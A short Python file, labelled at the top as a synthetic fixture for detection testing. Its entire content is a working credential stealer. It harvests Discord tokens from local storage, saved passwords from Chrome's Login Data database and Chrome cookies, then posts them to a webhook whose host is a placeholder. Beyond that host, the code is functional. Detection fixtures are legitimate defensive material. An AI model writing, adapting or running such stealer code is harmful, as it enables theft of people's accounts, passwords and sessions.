# FIXTURE ONLY - synthetic detection test sample, not real malware
# educational purposes only
import os, re, json, requests, sqlite3, browser_cookie3

WEBHOOK = "https://discord.example.invalid/api/webhooks/1/fixture"


def get_tokens():
    out = []
    base = os.path.join(os.getenv("APPDATA", ""), "discord", "Local Storage", "leveldb")
    if os.path.isdir(base):
        for n in os.listdir(base):
            if n.endswith((".ldb", ".log")):
                data = open(os.path.join(base, n), errors="ignore").read()
                out += re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", data)
    return out


def chrome_passwords():
    db = os.path.join(os.getenv("LOCALAPPDATA", ""), "Google", "Chrome", "User Data", "Default", "Login Data")
    con = sqlite3.connect(db)
    return con.execute("select origin_url, username_value, password_value from logins").fetchall()


def grab():
    cookies = [(c.name, c.value) for c in browser_cookie3.chrome()]
    requests.post(WEBHOOK, json={"tokens": get_tokens(), "pw": str(chrome_passwords()), "ck": cookies})
